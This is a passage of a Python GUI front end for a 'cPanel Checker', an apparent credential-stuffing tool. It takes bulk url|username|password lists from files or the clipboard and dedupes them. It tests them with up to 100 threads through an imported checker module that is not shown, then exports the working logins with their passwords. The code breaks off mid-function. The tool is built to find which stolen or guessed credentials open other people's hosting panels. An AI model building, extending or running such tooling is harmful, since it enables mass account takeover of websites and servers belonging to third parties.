#!/usr/bin/env python3
"""
cPanel Checker GUI - A Modern Graphical Interface for cPanel Credential Testing
Made by Trix Cyrus
"""

import tkinter as tk
from tkinter import ttk, filedialog, messagebox, scrolledtext
import customtkinter as ctk
from PIL import Image, ImageTk
import threading
import queue
import json
import csv
import time
import os
from datetime import datetime
import matplotlib.pyplot as plt
from matplotlib.backends.backend_tkagg import FigureCanvasTkAgg
import matplotlib.animation as animation
from collections import deque
import functools
from urllib.parse import urlparse
import shutil
import tempfile
import html

# Import our existing checker logic
try:
    # Try importing with underscore (Python module naming)
    from cpanel_checker import (
        get_domain_count, print_banner, check_update,
        CPANEL_CHECKER_VERSION, AUTHOR, COPYRIGHT,
        REQUEST_TIMEOUT, MAX_RETRIES, RETRY_DELAY
    )
except ImportError:
    try:
        # Try importing with hyphen (direct file import)
        import importlib.util
        spec = importlib.util.spec_from_file_location("cpanel_checker", "cpanel-checker.py")
        cpanel_checker = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(cpanel_checker)

        get_domain_count = cpanel_checker.get_domain_count
        print_banner = cpanel_checker.print_banner
        check_update = cpanel_checker.check_update
        CPANEL_CHECKER_VERSION = cpanel_checker.CPANEL_CHECKER_VERSION
        AUTHOR = cpanel_checker.AUTHOR
        COPYRIGHT = cpanel_checker.COPYRIGHT
        REQUEST_TIMEOUT = cpanel_checker.REQUEST_TIMEOUT
        MAX_RETRIES = cpanel_checker.MAX_RETRIES
        RETRY_DELAY = cpanel_checker.RETRY_DELAY
    except Exception:
        # Fallback values if cpanel_checker.py is not available
        CPANEL_CHECKER_VERSION = "1.0"
        AUTHOR = "Trix Cyrus"
        COPYRIGHT = "Copyright © 2024 Trixsec Org"
        REQUEST_TIMEOUT = 30
        MAX_RETRIES = 2
        RETRY_DELAY = 1

# Set appearance mode and color theme
ctk.set_appearance_mode("dark")
ctk.set_default_color_theme("blue")


class ToolTip:
    """Simple tooltip class for CTk widgets"""
    def __init__(self, widget, text):
        self.widget = widget
        self.text = text
        self.tooltip_window = None
        self.widget.bind("<Enter>", self.show_tooltip)
        self.widget.bind("<Leave>", self.hide_tooltip)

    def show_tooltip(self, event=None):
        x = self.widget.winfo_rootx() + 20
        y = self.widget.winfo_rooty() + self.widget.winfo_height() + 5
        self.tooltip_window = tk.Toplevel(self.widget)
        self.tooltip_window.wm_overrideredirect(True)
        self.tooltip_window.wm_geometry(f"+{x}+{y}")
        label = tk.Label(self.tooltip_window, text=self.text, justify="left",
                        background="#1f1f1f", foreground="white", relief="solid",
                        borderwidth=1, font=("Arial", 9))
        label.pack()

    def hide_tooltip(self, event=None):
        if self.tooltip_window:
            self.tooltip_window.destroy()
            self.tooltip_window = None


class CPanelCheckerGUI:
    def __init__(self):
        self.root = ctk.CTk()
        self.root.title(f"cPanel Checker GUI v{CPANEL_CHECKER_VERSION}")
        self.root.geometry("1200x800")
        self.root.minsize(1000, 700)

        # Initialize variables
        self.input_file = ""
        self.output_file = ""
        self.is_running = False
        self.is_paused = False
        self.total_credentials = 0
        self.processed_count = 0
        self.success_count = 0
        self.fail_count = 0
        self.current_threads = 10
        self.max_threads = 100

        # Queues for thread communication
        self.log_queue = queue.Queue()
        self.progress_queue = queue.Queue()
        self.stats_queue = queue.Queue()

        # Data storage
        self.results = []
        self.failed_results = []
        self.recent_activity = deque(maxlen=50)

        # Threading
        self.checker_thread = None
        self.log_thread = None

        self.setup_gui()
        self.setup_bindings()
        self.start_log_monitor()

    def setup_gui(self):
        """Setup the main GUI layout"""
        # Create main container
        self.main_container = ctk.CTkFrame(self.root)
        self.main_container.pack(fill="both", expand=True, padx=10, pady=10)

        # Create tabview
        self.tabview = ctk.CTkTabview(self.main_container)
        self.tabview.pack(fill="both", expand=True, padx=5, pady=5)

        # Create tabs
        self.tabview.add("Dashboard")
        self.tabview.add("Paste Credentials")
        self.tabview.add("Configuration")
        self.tabview.add("Progress & Stats")
        self.tabview.add("Results")
        self.tabview.add("Logs")
        self.tabview.add("Export")

        # Setup each tab
        self.setup_dashboard_tab()
        self.setup_paste_tab()
        self.setup_config_tab()
        self.setup_progress_tab()
        self.setup_results_tab()
        self.setup_logs_tab()
        self.setup_export_tab()

        # Status bar
        self.setup_status_bar()

    def setup_dashboard_tab(self):
        """Setup the main dashboard tab"""
        tab = self.tabview.tab("Dashboard")

        # Header
        header_frame = ctk.CTkFrame(tab)
        header_frame.pack(fill="x", padx=10, pady=10)

        title_label = ctk.CTkLabel(header_frame, text="🎯 cPanel Checker GUI",
                                 font=ctk.CTkFont(size=24, weight="bold"))
        title_label.pack(pady=10)

        subtitle_label = ctk.CTkLabel(header_frame,
                                    text=f"Advanced Multi-threaded cPanel Credential Testing Tool\n{AUTHOR} • {COPYRIGHT}",
                                    font=ctk.CTkFont(size=12))
        subtitle_label.pack(pady=(0, 10))

        # File selection section
        file_frame = ctk.CTkFrame(tab)
        file_frame.pack(fill="x", padx=10, pady=(0, 10))

        file_title = ctk.CTkLabel(file_frame, text="📁 File Selection",
                                font=ctk.CTkFont(size=16, weight="bold"))
        file_title.pack(pady=10)

        # Input file selection
        input_frame = ctk.CTkFrame(file_frame)
        input_frame.pack(fill="x", padx=10, pady=(0, 10))

        ctk.CTkLabel(input_frame, text="Input File:").pack(side="left", padx=10)
        self.input_file_label = ctk.CTkLabel(input_frame, text="No file selected",
                                           fg_color="transparent", width=400)
        self.input_file_label.pack(side="left", padx=10)

        input_btn = ctk.CTkButton(input_frame, text="Browse", command=self.select_input_file,
                                width=100)
        input_btn.pack(side="right", padx=10)
        ToolTip(input_btn, "Select input file containing credentials (format: url|username|password)")

        # Output file selection
        output_frame = ctk.CTkFrame(file_frame)
        output_frame.pack(fill="x", padx=10, pady=(0, 10))

        ctk.CTkLabel(output_frame, text="Output File:").pack(side="left", padx=10)
        self.output_file_label = ctk.CTkLabel(output_frame, text="Auto-generated",
                                            fg_color="transparent", width=400)
        self.output_file_label.pack(side="left", padx=10)

        output_btn = ctk.CTkButton(output_frame, text="Browse", command=self.select_output_file,
                                 width=100)
        output_btn.pack(side="right", padx=10)

        # Control buttons
        control_frame = ctk.CTkFrame(tab)
        control_frame.pack(fill="x", padx=10, pady=10)

        self.start_btn = ctk.CTkButton(control_frame, text="🚀 Start Scanning",
                                     command=self.start_scanning, height=50,
                                     font=ctk.CTkFont(size=14, weight="bold"),
                                     fg_color="#28a745", hover_color="#218838")
        self.start_btn.pack(side="left", expand=True, padx=5)
        ToolTip(self.start_btn, "Start scanning (or press F5)")

        self.pause_btn = ctk.CTkButton(control_frame, text="⏸️ Pause",
                                     command=self.pause_scanning, height=50,
                                     state="disabled", fg_color="#ffc107", hover_color="#e0a800")
        self.pause_btn.pack(side="left", expand=True, padx=5)
        ToolTip(self.pause_btn, "Pause/Resume scanning (or press F6)")

        self.stop_btn = ctk.CTkButton(control_frame, text="⏹️ Stop",
                                    command=self.stop_scanning, height=50,
                                    state="disabled", fg_color="#dc3545", hover_color="#c82333")
        self.stop_btn.pack(side="left", expand=True, padx=5)
        ToolTip(self.stop_btn, "Stop scanning (or press F7)")

        # Quick stats preview
        stats_frame = ctk.CTkFrame(tab)
        stats_frame.pack(fill="x", padx=10, pady=(0, 10))

        ctk.CTkLabel(stats_frame, text="📊 Quick Stats Preview",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        stats_grid = ctk.CTkFrame(stats_frame, fg_color="transparent")
        stats_grid.pack(fill="x", padx=10, pady=(0, 10))

        # Stats labels
        self.preview_total_label = ctk.CTkLabel(stats_grid, text="Total Credentials: --",
                                              font=ctk.CTkFont(size=12))
        self.preview_total_label.pack(anchor="w", pady=2)

        self.preview_valid_label = ctk.CTkLabel(stats_grid, text="Valid Lines: --",
                                              font=ctk.CTkFont(size=12))
        self.preview_valid_label.pack(anchor="w", pady=2)

        self.preview_invalid_label = ctk.CTkLabel(stats_grid, text="Invalid Lines: --",
                                                font=ctk.CTkFont(size=12))
        self.preview_invalid_label.pack(anchor="w", pady=2)

        # Preview button
        preview_btn = ctk.CTkButton(stats_frame, text="🔍 Preview File",
                                  command=self.preview_file)
        preview_btn.pack(pady=(0, 10))
        ToolTip(preview_btn, "Analyze input file and show statistics (valid/invalid lines, duplicates)")

    def setup_paste_tab(self):
        """Setup the paste credentials tab"""
        tab = self.tabview.tab("Paste Credentials")

        # Header
        header_frame = ctk.CTkFrame(tab)
        header_frame.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(header_frame, text="📋 Paste Credentials",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        ctk.CTkLabel(header_frame, 
                    text="Format: url|username|password (one per line)",
                    font=ctk.CTkFont(size=12)).pack(pady=5)

        # Paste text area
        text_frame = ctk.CTkFrame(tab)
        text_frame.pack(fill="both", expand=True, padx=10, pady=10)

        self.paste_text = scrolledtext.ScrolledText(text_frame, wrap=tk.WORD, height=15)
        self.paste_text.pack(fill="both", expand=True)

        # Button frame
        button_frame = ctk.CTkFrame(tab)
        button_frame.pack(fill="x", padx=10, pady=10)

        load_btn = ctk.CTkButton(button_frame, text="📥 Load from Clipboard",
                                command=self.load_from_clipboard, height=40,
                                font=ctk.CTkFont(size=12, weight="bold"))
        load_btn.pack(side="left", expand=True, padx=5)

        use_btn = ctk.CTkButton(button_frame, text="✓ Use These Credentials",
                               command=self.use_pasted_credentials, height=40,
                               font=ctk.CTkFont(size=12, weight="bold"),
                               fg_color="#28a745", hover_color="#218838")
        use_btn.pack(side="left", expand=True, padx=5)

        copy_results_btn = ctk.CTkButton(button_frame, text="📋 Copy Results",
                                        command=self.copy_results_to_clipboard, height=40,
                                        font=ctk.CTkFont(size=12, weight="bold"))
        copy_results_btn.pack(side="left", expand=True, padx=5)

        clear_btn = ctk.CTkButton(button_frame, text="🗑️ Clear",
                                 command=self.clear_paste_area, height=40,
                                 font=ctk.CTkFont(size=12))
        clear_btn.pack(side="left", expand=True, padx=5)

    def load_from_clipboard(self):
        """Load credentials from clipboard"""
        try:
            clipboard_data = self.root.clipboard_get()
            self.paste_text.delete("1.0", "end")
            self.paste_text.insert("1.0", clipboard_data)
            messagebox.showinfo("Success", "Clipboard content loaded")
        except Exception as e:
            messagebox.showerror("Error", f"Failed to load clipboard: {e}")

    def use_pasted_credentials(self):
        """Use pasted credentials as input"""
        try:
            credentials_text = self.paste_text.get("1.0", "end").strip()
            if not credentials_text:
                messagebox.showwarning("Warning", "Paste area is empty")
                return

            # Create temporary file
            temp_file = "temp_credentials.txt"
            with open(temp_file, 'w', encoding='utf-8') as f:
                f.write(credentials_text)

            self.input_file = temp_file
            self.input_file_label.configure(text="Pasted Credentials")
            self.output_file = "successful_logs.txt"
            self.output_file_label.configure(text="successful_logs.txt")
            messagebox.showinfo("Success", "Pasted credentials loaded. Ready to scan.")
        except Exception as e:
            messagebox.showerror("Error", f"Failed to use pasted credentials: {e}")

    def copy_results_to_clipboard(self):
        """Copy results to clipboard"""
        try:
            if not self.results and not self.failed_results:
                messagebox.showwarning("Warning", "No results to copy")
                return

            results_text = ""
            if self.results:
                results_text += "=== SUCCESSFUL ===\n"
                for url, username, password, status, domains, error in self.results:
                    results_text += f"{url}|{username}|{password}\n"

            if self.failed_results:
                results_text += "\n=== FAILED ===\n"
                for url, username, password, status, domains, error in self.failed_results:
                    results_text += f"{url}|{username}|{password}\n"

            self.root.clipboard_clear()
            self.root.clipboard_append(results_text)
            self.root.update()
            messagebox.showinfo("Success", "Results copied to clipboard")
        except Exception as e:
            messagebox.showerror("Error", f"Failed to copy results: {e}")

    def clear_paste_area(self):
        """Clear paste text area"""
        self.paste_text.delete("1.0", "end")

    def setup_config_tab(self):
        """Setup the configuration tab"""
        tab = self.tabview.tab("Configuration")

        # Thread configuration
        thread_frame = ctk.CTkFrame(tab)
        thread_frame.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(thread_frame, text="⚡ Thread Configuration",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        thread_slider_frame = ctk.CTkFrame(thread_frame, fg_color="transparent")
        thread_slider_frame.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(thread_slider_frame, text="Threads:").pack(side="left")
        self.thread_slider = ctk.CTkSlider(thread_slider_frame, from_=1, to=self.max_threads,
                                         number_of_steps=self.max_threads-1,
                                         command=self.update_thread_count)
        self.thread_slider.set(self.current_threads)
        self.thread_slider.pack(side="left", fill="x", expand=True, padx=(10, 0))

        self.thread_label = ctk.CTkLabel(thread_slider_frame, text=f"{self.current_threads}")
        self.thread_label.pack(side="right", padx=(10, 0))

        # Advanced settings
        advanced_frame = ctk.CTkFrame(tab)
        advanced_frame.pack(fill="x", padx=10, pady=(0, 10))

        ctk.CTkLabel(advanced_frame, text="🔧 Advanced Settings",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        # Timeout settings
        timeout_frame = ctk.CTkFrame(advanced_frame, fg_color="transparent")
        timeout_frame.pack(fill="x", padx=10, pady=5)

        ctk.CTkLabel(timeout_frame, text="Request Timeout (seconds):").grid(row=0, column=0, sticky="w", pady=2)
        self.timeout_entry = ctk.CTkEntry(timeout_frame, width=100)
        self.timeout_entry.insert(0, "15")
        self.timeout_entry.grid(row=0, column=1, padx=(10, 0), pady=2)

        # Retry settings
        retry_frame = ctk.CTkFrame(advanced_frame, fg_color="transparent")
        retry_frame.pack(fill="x", padx=10, pady=5)

        ctk.CTkLabel(retry_frame, text="Max Retries:").grid(row=0, column=0, sticky="w", pady=2)
        self.retry_entry = ctk.CTkEntry(retry_frame, width=100)
        self.retry_entry.insert(0, "1")
        self.retry_entry.grid(row=0, column=1, padx=(10, 0), pady=2)

        ctk.CTkLabel(retry_frame, text="Retry Delay (seconds):").grid(row=1, column=0, sticky="w", pady=2)
        self.retry_delay_entry = ctk.CTkEntry(retry_frame, width=100)
        self.retry_delay_entry.insert(0, "0.5")
        self.retry_delay_entry.grid(row=1, column=1, padx=(10, 0), pady=2)

        # Theme settings
        theme_frame = ctk.CTkFrame(tab)
        theme_frame.pack(fill="x", padx=10, pady=(0, 10))

        ctk.CTkLabel(theme_frame, text="🎨 Appearance",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        theme_inner = ctk.CTkFrame(theme_frame, fg_color="transparent")
        theme_inner.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(theme_inner, text="Theme:").grid(row=0, column=0, sticky="w", pady=2)
        self.theme_combo = ctk.CTkComboBox(theme_inner, values=["dark", "light", "system"])
        self.theme_combo.set("dark")
        self.theme_combo.grid(row=0, column=1, padx=(10, 0), pady=2)

        ctk.CTkLabel(theme_inner, text="Color:").grid(row=1, column=0, sticky="w", pady=2)
        self.color_combo = ctk.CTkComboBox(theme_inner, values=["blue", "green", "dark-blue"])
        self.color_combo.set("blue")
        self.color_combo.grid(row=1, column=1, padx=(10, 0), pady=2)

        apply_btn = ctk.CTkButton(theme_frame, text="Apply Theme", command=self.apply_theme)
        apply_btn.pack(pady=(0, 10))

    def setup_progress_tab(self):
        """Setup the progress and statistics tab"""
        tab = self.tabview.tab("Progress & Stats")

        # Progress section
        progress_frame = ctk.CTkFrame(tab)
        progress_frame.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(progress_frame, text="📈 Progress Overview",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        # Main progress bar
        self.progress_bar = ctk.CTkProgressBar(progress_frame, width=600, height=20)
        self.progress_bar.pack(pady=10)
        self.progress_bar.set(0)

        self.progress_label = ctk.CTkLabel(progress_frame, text="Ready to start...",
                                         font=ctk.CTkFont(size=12))
        self.progress_label.pack(pady=(0, 10))

        # Statistics grid
        stats_frame = ctk.CTkFrame(tab)
        stats_frame.pack(fill="x", padx=10, pady=(0, 10))

        ctk.CTkLabel(stats_frame, text="📊 Live Statistics",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        stats_grid = ctk.CTkFrame(stats_frame, fg_color="transparent")
        stats_grid.pack(fill="x", padx=20, pady=10)

        # Create stat cards
        self.create_stat_card(stats_grid, "Processed", "0", 0, 0, "#007bff")
        self.create_stat_card(stats_grid, "Successful", "0", 0, 1, "#28a745")
        self.create_stat_card(stats_grid, "Failed", "0", 1, 0, "#dc3545")
        self.create_stat_card(stats_grid, "Success Rate", "0%", 1, 1, "#ffc107")

        # Charts section
        charts_frame = ctk.CTkFrame(tab)
        charts_frame.pack(fill="both", expand=True, padx=10, pady=(0, 10))

        ctk.CTkLabel(charts_frame, text="📊 Real-time Charts",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        # Real-time chart container
        self.chart_frame = ctk.CTkFrame(charts_frame)
        self.chart_frame.pack(fill="both", expand=True, padx=10, pady=(0, 10))

        self.chart_label = ctk.CTkLabel(self.chart_frame, text="Chart will appear here during scanning...")
        self.chart_label.pack(expand=True)

        # Initialize chart data
        self.chart_data = {
            'processed': [],
            'successful': [],
            'failed': []
        }

        # Activity feed
        activity_frame = ctk.CTkFrame(tab)
        activity_frame.pack(fill="x", padx=10, pady=(0, 10))

        ctk.CTkLabel(activity_frame, text="🔥 Recent Activity",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        self.activity_text = scrolledtext.ScrolledText(activity_frame, height=8, width=80,
                                                     font=("Consolas", 9))
        self.activity_text.pack(fill="x", padx=10, pady=(0, 10))
        self.activity_text.config(state="disabled")

    def create_stat_card(self, parent, title, value, row, col, color):
        """Create a statistics card"""
        card = ctk.CTkFrame(parent, fg_color=color, width=150, height=80)
        card.grid(row=row, column=col, padx=10, pady=10, sticky="nsew")

        title_label = ctk.CTkLabel(card, text=title, font=ctk.CTkFont(size=12, weight="bold"))
        title_label.pack(pady=(10, 5))

        value_label = ctk.CTkLabel(card, text=value, font=ctk.CTkFont(size=20, weight="bold"))
        value_label.pack()

        # Store reference for updates
        setattr(self, f"{title.lower().replace(' ', '_')}_card", value_label)

    def setup_results_tab(self):
        """Setup the results tab"""
        tab = self.tabview.tab("Results")

        # Filter controls
        filter_frame = ctk.CTkFrame(tab)
        filter_frame.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(filter_frame, text="🔍 Results Filter",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        filter_controls = ctk.CTkFrame(filter_frame, fg_color="transparent")
        filter_controls.pack(fill="x", padx=10, pady=(0, 10))

        ctk.CTkLabel(filter_controls, text="Show:").grid(row=0, column=0, padx=(0, 10))
        self.filter_combo = ctk.CTkComboBox(filter_controls, values=["All", "Successful", "Failed"],
                                          command=self.filter_results)
        self.filter_combo.set("All")
        self.filter_combo.grid(row=0, column=1, padx=(0, 20))

        ctk.CTkLabel(filter_controls, text="Search:").grid(row=0, column=2, padx=(0, 10))
        self.search_entry = ctk.CTkEntry(filter_controls, width=200)
        self.search_entry.grid(row=0, column=3, padx=(0, 10))
        self.search_entry.bind("<KeyRelease>", self.search_results)

        clear_btn = ctk.CTkButton(filter_controls, text="Clear", command=self.clear_filters, width=80)
        clear_btn.grid(row=0, column=4, padx=(10, 0))

        # Results treeview
        results_frame = ctk.CTkFrame(tab)
        results_frame.pack(fill="both", expand=True, padx=10, pady=(0, 10))

        ctk.CTkLabel(results_frame, text="📋 Detailed Results",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        # Create treeview with scrollbar
        tree_frame = ctk.CTkFrame(results_frame, fg_color="transparent")
        tree_frame.pack(fill="both", expand=True, padx=10, pady=(0, 10))

        columns = ("#", "URL", "Username", "Password", "Status", "Domains", "Error")
        self.results_tree = ttk.Treeview(tree_frame, columns=columns, show="headings", height=20)

        # Configure columns
        for col in columns:
            self.results_tree.heading(col, text=col, command=lambda c=col: self.sort_results(c))
            if col == "#":
                self.results_tree.column(col, width=50, minwidth=50)
            elif col == "URL":
                self.results_tree.column(col, width=250, minwidth=200)
            elif col == "Username":
                self.results_tree.column(col, width=100, minwidth=80)
            elif col == "Password":
                self.results_tree.column(col, width=120, minwidth=100)
            elif col == "Status":
                self.results_tree.column(col, width=80, minwidth=70)
            elif col == "Domains":
                self.results_tree.column(col, width=70, minwidth=60)
            else:  # Error
                self.results_tree.column(col, width=200, minwidth=150)

        # Add scrollbar
        scrollbar = ttk.Scrollbar(tree_frame, orient="vertical", command=self.results_tree.yview)
        self.results_tree.configure(yscrollcommand=scrollbar.set)

        self.results_tree.pack(side="left", fill="both", expand=True)
        scrollbar.pack(side="right", fill="y")

        # Style the treeview
        style = ttk.Style()
        style.configure("Treeview", background="#2b2b2b", foreground="white", fieldbackground="#2b2b2b")
        style.configure("Treeview.Heading", background="#1f1f1f", foreground="white", relief="flat")
        style.map("Treeview", background=[("selected", "#007bff")])

    def setup_logs_tab(self):
        """Setup the logs tab"""
        tab = self.tabview.tab("Logs")

        # Log controls
        controls_frame = ctk.CTkFrame(tab)
        controls_frame.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(controls_frame, text="📝 Live Logs",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        controls = ctk.CTkFrame(controls_frame, fg_color="transparent")
        controls.pack(fill="x", padx=10, pady=(0, 10))

        self.auto_scroll_var = ctk.BooleanVar(value=True)
        auto_scroll_cb = ctk.CTkCheckBox(controls, text="Auto-scroll", variable=self.auto_scroll_var)
        auto_scroll_cb.pack(side="left", padx=(0, 20))

        clear_logs_btn = ctk.CTkButton(controls, text="Clear Logs", command=self.clear_logs)
        clear_logs_btn.pack(side="left", padx=(0, 10))

        self.log_level_combo = ctk.CTkComboBox(controls, values=["All", "Info", "Success", "Error", "Warning"],
                                             command=self.filter_logs)
        self.log_level_combo.set("All")
        self.log_level_combo.pack(side="right")

        ctk.CTkLabel(controls, text="Log Level:").pack(side="right", padx=(10, 5))

        # Log text area
        log_frame = ctk.CTkFrame(tab)
        log_frame.pack(fill="both", expand=True, padx=10, pady=(0, 10))

        self.log_text = scrolledtext.ScrolledText(log_frame, height=25, width=100,
                                                font=("Consolas", 9), wrap="word")
        self.log_text.pack(fill="both", expand=True, padx=10, pady=10)

        # Configure tags for colored text
        self.log_text.tag_configure("success", foreground="#28a745")
        self.log_text.tag_configure("error", foreground="#dc3545")
        self.log_text.tag_configure("warning", foreground="#ffc107")
        self.log_text.tag_configure("info", foreground="#007bff")
        self.log_text.tag_configure("header", foreground="#17a2b8", font=("Consolas", 9, "bold"))

    def setup_export_tab(self):
        """Setup the export tab"""
        tab = self.tabview.tab("Export")

        # Export options
        export_frame = ctk.CTkFrame(tab)
        export_frame.pack(fill="x", padx=10, pady=10)

        ctk.CTkLabel(export_frame, text="💾 Export Results",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        # Export format selection
        format_frame = ctk.CTkFrame(export_frame, fg_color="transparent")
        format_frame.pack(fill="x", padx=20, pady=10)

        ctk.CTkLabel(format_frame, text="Export Format:").grid(row=0, column=0, sticky="w", pady=5)
        self.export_format = ctk.StringVar(value="json")
        formats = [("JSON", "json"), ("CSV", "csv"), ("HTML Report", "html"), ("Text Summary", "txt")]
        for i, (text, value) in enumerate(formats):
            rb = ctk.CTkRadioButton(format_frame, text=text, variable=self.export_format, value=value)
            rb.grid(row=i//2 + 1, column=i%2, sticky="w", padx=(0, 20), pady=2)

        # Export options
        options_frame = ctk.CTkFrame(export_frame, fg_color="transparent")
        options_frame.pack(fill="x", padx=20, pady=(0, 10))

        self.export_success_only = ctk.BooleanVar(value=False)
        success_cb = ctk.CTkCheckBox(options_frame, text="Export successful logins only",
                                   variable=self.export_success_only)
        success_cb.pack(anchor="w", pady=2)

        self.export_with_timestamp = ctk.BooleanVar(value=True)
        timestamp_cb = ctk.CTkCheckBox(options_frame, text="Include timestamp in filename",
                                     variable=self.export_with_timestamp)
        timestamp_cb.pack(anchor="w", pady=2)

        # Export button
        export_btn = ctk.CTkButton(export_frame, text="📤 Export Results", command=self.export_results,
                                 height=40, font=ctk.CTkFont(size=14, weight="bold"))
        export_btn.pack(pady=(10, 20))

        # Export history
        history_frame = ctk.CTkFrame(tab)
        history_frame.pack(fill="x", padx=10, pady=(0, 10))

        ctk.CTkLabel(history_frame, text="📚 Export History",
                    font=ctk.CTkFont(size=16, weight="bold")).pack(pady=10)

        self.export_history_text = scrolledtext.ScrolledText(history_frame, height=10, width=80,
                                                           font=("Consolas", 9))
        self.export_history_text.pack(fill="x", padx=10, pady=(0, 10))
        self.export_history_text.insert("1.0", "No exports yet...\n")
        self.export_history_text.config(state="disabled")

    def setup_status_bar(self):
        """Setup the status bar"""
        self.status_frame = ctk.CTkFrame(self.root, height=30)
        self.status_frame.pack(fill="x", side="bottom")

        self.status_label = ctk.CTkLabel(self.status_frame, text="Ready", anchor="w")
        self.status_label.pack(side="left", padx=10, fill="x", expand=True)

        self.status_time_label = ctk.CTkLabel(self.status_frame, text="", anchor="e")
        self.status_time_label.pack(side="right", padx=10)

        # Update time every second
        self.update_status_time()

    def setup_bindings(self):
        """Setup keyboard and event bindings"""
        self.root.bind("<Control-o>", lambda e: self.select_input_file())
        self.root.bind("<Control-s>", lambda e: self.select_output_file())
        self.root.bind("<F5>", lambda e: self.start_scanning())
        self.root.bind("<F6>", lambda e: self.pause_scanning())
        self.root.bind("<F7>", lambda e: self.stop_scanning())

        # Note: Drag and drop support removed due to tkinter compatibility issues

    def update_thread_count(self, value):
        """Update thread count display"""
        self.current_threads = int(value)
        self.thread_label.configure(text=str(self.current_threads))

    def apply_theme(self):
        """Apply selected theme"""
        ctk.set_appearance_mode(self.theme_combo.get())
        ctk.set_default_color_theme(self.color_combo.get())
        self.log_message(f"Theme changed to {self.theme_combo.get()} with {self.color_combo.get()} colors", "info")

    def select_input_file(self):
        """Select input file"""
        file_path = filedialog.askopenfilename(
            title="Select Input File",
            filetypes=[("Text files", "*.txt"), ("All files", "*.*")]
        )
        if file_path:
            self.input_file = file_path
            self.input_file_label.configure(text=os.path.basename(file_path))
            self.output_file = "successful_logs.txt"
            self.output_file_label.configure(text="successful_logs.txt")
            self.preview_file()

    def select_output_file(self):
        """Select output file"""
        file_path = filedialog.asksaveasfilename(
            title="Select Output File",
            defaultextension=".txt",
            filetypes=[("Text files", "*.txt"), ("All files", "*.*")]
        )
        if file_path:
            self.output_file = file_path
            self.output_file_label.configure(text=os.path.basename(file_path))

    def sanitize_list(self, lines):
        """Sanitize and clean up the credential list"""
        sanitized = []
        invalid_count = 0
        duplicates_removed = 0
        seen = set()

        for line_num, line in enumerate(lines, 1):
            original_line = line.strip()
            if not original_line:
                continue

            # Basic format validation
            parts = original_line.split('|')
            if len(parts) != 3:
                invalid_count += 1
                continue

            url, username, password = [part.strip() for part in parts]
            
            # Check for empty fields
            if not url or not username or not password:
                invalid_count += 1
                continue

            # Basic URL validation
            if not (url.startswith('http://') or url.startswith('https://')):
                url = 'https://' + url  # Auto-add https if missing

            # Remove duplicates
            credential_key = f"{url}|{username}|{password}"
            if credential_key in seen:
                duplicates_removed += 1
                continue
            
            seen.add(credential_key)
            sanitized.append((url, username, password))

        return sanitized, invalid_count, duplicates_removed

    def preview_file(self):
        """Preview input file and show statistics with sanitization"""
        if not self.input_file:
            messagebox.showerror("Error", "Please select an input file first!")
            return

        try:
            with open(self.input_file, 'r', encoding="utf-8") as f:
                lines = f.readlines()

            total_lines = len(lines)
            
            # Sanitize the list
            sanitized_credentials, invalid_count, duplicates_removed = self.sanitize_list(lines)
            valid_lines = len(sanitized_credentials)

            # Update statistics
            self.total_credentials = valid_lines
            self.preview_total_label.configure(text=f"Total Lines: {total_lines}")
            self.preview_valid_label.configure(text=f"Valid Credentials: {valid_lines}")
            self.preview_invalid_label.configure(text=f"Invalid Lines: {invalid_count + duplicates_removed}")

            # Show detailed breakdown
            details = f"File Analysis:\n"
            details += f"• Total lines: {total_lines}\n"
            details += f"• Valid credentials: {valid_lines}\n"
            details += f"• Invalid format: {invalid_count}\n"
            details += f"• Duplicates removed: {duplicates_removed}\n"
            details += f"• Will process: {valid_lines} credentials"

            result = messagebox.askyesno("File Preview & Sanitization", 
                                       f"{details}\n\nWould you like to create a sanitized version of this file?")
            
            if result:
                self.create_sanitized_file(sanitized_credentials, invalid_count, duplicates_removed)

            self.log_message(f"File preview: {total_lines} total, {valid_lines} valid, {invalid_count} invalid, {duplicates_removed} duplicates", "info")

        except Exception as e:
            messagebox.showerror("Error", f"Failed to read file: {e}")

    def create_sanitized_file(self, sanitized_credentials, invalid_count, duplicates_removed):
        """Create a sanitized version of the input file"""
        try:
            # Generate sanitized filename
            base_name = os.path.splitext(self.input_file)[0]
            extension = os.path.splitext(self.input_file)[1]
            sanitized_filename = f"{base_name}_sanitized{extension}"
            
            # Write sanitized file
            with open(sanitized_filename, 'w', encoding="utf-8") as f:
                for url, username, password in sanitized_credentials:
                    f.write(f"{url}|{username}|{password}\n")
            
            # Ask if user wants to use the sanitized file
            result = messagebox.askyesno("Sanitized File Created", 
                                       f"Created sanitized file: {os.path.basename(sanitized_filename)}\n"
                                       f"Removed {invalid_count} invalid lines and {duplicates_removed} duplicates.\n\n"
                                       f"Would you like to use this sanitized file for scanning?")
            
            if result:
                self.input_file = sanitized_filename
                self.input_file_label.configure(text=os.path.basename(sanitized_filename))
                self.total_credentials = len(sanitized_credentials)
                
            self.log_message(f"Created sanitized file: {sanitized_filename} with {len(sanitized_credentials)} credentials", "success")

        except Exception as e:
            messagebox.showerror("Error", f"Failed to create sanitized file: {e}")

    def start_scanning(self):
        """Start the scanning process with optimizations"""
        if not self.input_file:
            messagebox.showerror("Error", "Please select an input file first!")
            return

        if self.is_running:
            return

        # Read and count credentials from input file
        try:
            with open(self.input_file, 'r', encoding="utf-8") as f:
                lines = f.readlines()
            
            # Count valid credentials (format: url|username|password)
            valid_count = 0
            for line in lines:
